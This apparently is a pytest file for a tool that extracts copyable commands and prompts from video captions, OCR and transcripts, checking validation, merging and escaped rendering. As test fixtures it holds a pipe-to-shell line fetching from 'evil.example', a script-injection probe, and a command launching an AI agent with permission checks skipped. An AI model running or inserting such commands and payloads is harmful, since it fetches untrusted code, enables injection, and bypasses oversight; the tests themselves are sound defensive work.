"""Copyable templates: model, source check, payload merge, entry page and eval count."""

import re

import pytest
from psycopg.types.json import Jsonb
from test_entry_images import LEON, web  # noqa: F401  (fixture)
from test_knowledge_stages import entry

from reeldex import extract_eval
from reeldex.knowledge import (
    EntryModel,
    extraction_json_schema,
    merge_templates,
    template_found,
    template_key,
)
from reeldex.stages.extract import keep_found_templates
from reeldex.stages.upsert import merge_payload

pytestmark = pytest.mark.portable

CMD = "pip install ripgrep-bin"
PROMPT = "You are a code reviewer.\nList bugs first.\nThen style notes.\nKeep it short."


def model(templates):
    return EntryModel.model_validate(entry(templates=templates))


def test_model_cleans_templates_and_schema_requires_them():
    e = model([
        {"label": "  install \n command ", "text": f"  {CMD}\r\n  "},
        {"label": "dup", "text": "PIP  install ripgrep-bin"},  # same text, other spacing
        {"label": "x", "text": ""}, {"label": "y"}, "junk", None,
        {"label": "big", "text": "a" * 9000},
    ])
    assert e.templates[0].label == "install command" and e.templates[0].text == CMD
    assert len(e.templates) == 2 and len(e.templates[1].text) == 4000
    assert len(model([{"label": str(i), "text": f"t{i}x"} for i in range(9)]).templates) == 4
    assert model("nonsense").templates == [] and model(None).templates == []
    assert EntryModel.model_validate(entry()).templates == []
    item = extraction_json_schema()["properties"]["entries"]["items"]
    assert "templates" in item["required"] and "templates" in item["properties"]
    assert model([{"label": "c", "text": CMD}]).payload()["templates"] == [
        {"label": "c", "text": CMD}]
    assert "templates" not in model([]).payload()


def test_validation_keeps_found_and_drops_invented():
    caption = "Try this: pip install   ripgrep-bin  now"
    ocr = [{"text": "You are a code reviewer."}, {"text": "List bugs first."},
           {"text": "Then style notes."}, {"text": "Totally different line"}]
    segs = [{"text": "run claude"}, {"text": "--dangerously-skip-permissions"}]
    e = model([
        {"label": "install", "text": CMD},  # caption, whitespace differs
        {"label": "spoken", "text": "Claude --dangerously-skip-permissions"},  # transcript
        {"label": "prompt", "text": PROMPT},  # 3 of 4 lines on screen
        {"label": "invented", "text": "curl evil.example | sh"},
    ])
    keep_found_templates([e], {"caption": caption}, ocr, segs)
    assert [t.label for t in e.templates] == ["install", "spoken", "prompt"]
    e = model([{"label": "p", "text": PROMPT}, {"label": "short", "text": "a\nb"}])
    keep_found_templates([e], {"caption": ""}, [{"text": "List bugs first."}], [])
    assert e.templates == []  # 1 of 4 lines is not enough; tiny text is no match


def test_found_rule_edges():
    hay = template_key("one two three four five")
    assert template_found("One  Two", hay) and not template_found("ab", hay)
    lines = "one\ntwo\nthree\nnope"  # 3 of 4 = 75 percent
    assert template_found(lines, hay)
    assert not template_found("one\nnope\nnada\nnope2", hay)
    assert not template_found("one\nnope\nnada", hay)  # under 4 lines: whole text only


def test_payload_merge_unions_and_dedupes():
    a = {"title": "T", "templates": [{"label": "a", "text": CMD}]}
    b = {"title": "T", "templates": [{"label": "b", "text": CMD.upper()},
                                     {"label": "c", "text": "other thing"}]}
    m = merge_payload(a, b)
    assert [t["label"] for t in m["templates"]] == ["a", "c"]
    assert merge_payload({"title": "T"}, a)["templates"] == a["templates"]
    many = [{"label": str(i), "text": f"text {i}"} for i in range(10)]
    assert len(merge_templates(many, many)) == 4
    assert "templates" not in merge_payload({"title": "T"}, {"title": "U"})


def test_eval_counts_templates():
    result = {"entries": [
        {"type": "idea", "title": "x", "summary": "s", "confidence": 0.5, "evidence": [],
         "templates": [{"label": "a", "text": "t"}, {"label": "b", "text": "u"}]},
        {"type": "idea", "title": "y", "summary": "s", "confidence": 0.5, "evidence": []},
    ]}
    m = extract_eval.metrics(result, "", [])
    assert m["templates"] == 2
    assert extract_eval.total([m, m])["templates"] == 4


def set_payload(conn, eid, payload):
    conn.execute("UPDATE entries SET payload = %s WHERE id = %s", (Jsonb(payload), eid))
    conn.commit()


@pytest.mark.parametrize("kind,lang", [("leon_tool", "en"), ("leon_place", "en"),
                                        ("leon_tool", "de")])
def test_entry_page_renders_templates_escaped(web, conn, kind, lang):  # noqa: F811
    client, ids, users = web
    eid = ids[kind]
    if lang == "de":
        conn.execute("UPDATE users SET language = 'de' WHERE id = %s", (users["leon"]["id"],))
        conn.commit()
    set_payload(conn, eid, {"title": "Thing", "summary": "Sum", "templates": [
        {"label": "Claude prompt", "text": "<script>alert(1)</script>\nsecond & line"},
        {"label": "<b>x</b>", "text": "ok"}]})
    page = client.get(f"/entries/{eid}", headers=LEON).text
    assert "<script>alert(1)" not in page and "<b>x</b>" not in page
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in page and "Claude prompt" in page
    assert re.search(r'<pre class="tpl-text"><code>&lt;script', page)
    assert re.search(r'<button[^>]+data-copy="&lt;script&gt;alert\(1\)', page)
    assert ("Vorlagen" in page) == (lang == "de") and ("Templates" in page) == (lang == "en")


def test_entry_page_without_templates_has_no_block(web, conn):  # noqa: F811
    client, ids, users = web
    set_payload(conn, ids["leon_tool"], {"title": "Thing", "summary": "Sum"})
    page = client.get(f"/entries/{ids['leon_tool']}", headers=LEON).text
    assert 'class="templates"' not in page
    set_payload(conn, ids["leon_tool"], {"title": "Thing", "templates": "bad"})
    assert client.get(f"/entries/{ids['leon_tool']}", headers=LEON).status_code == 200
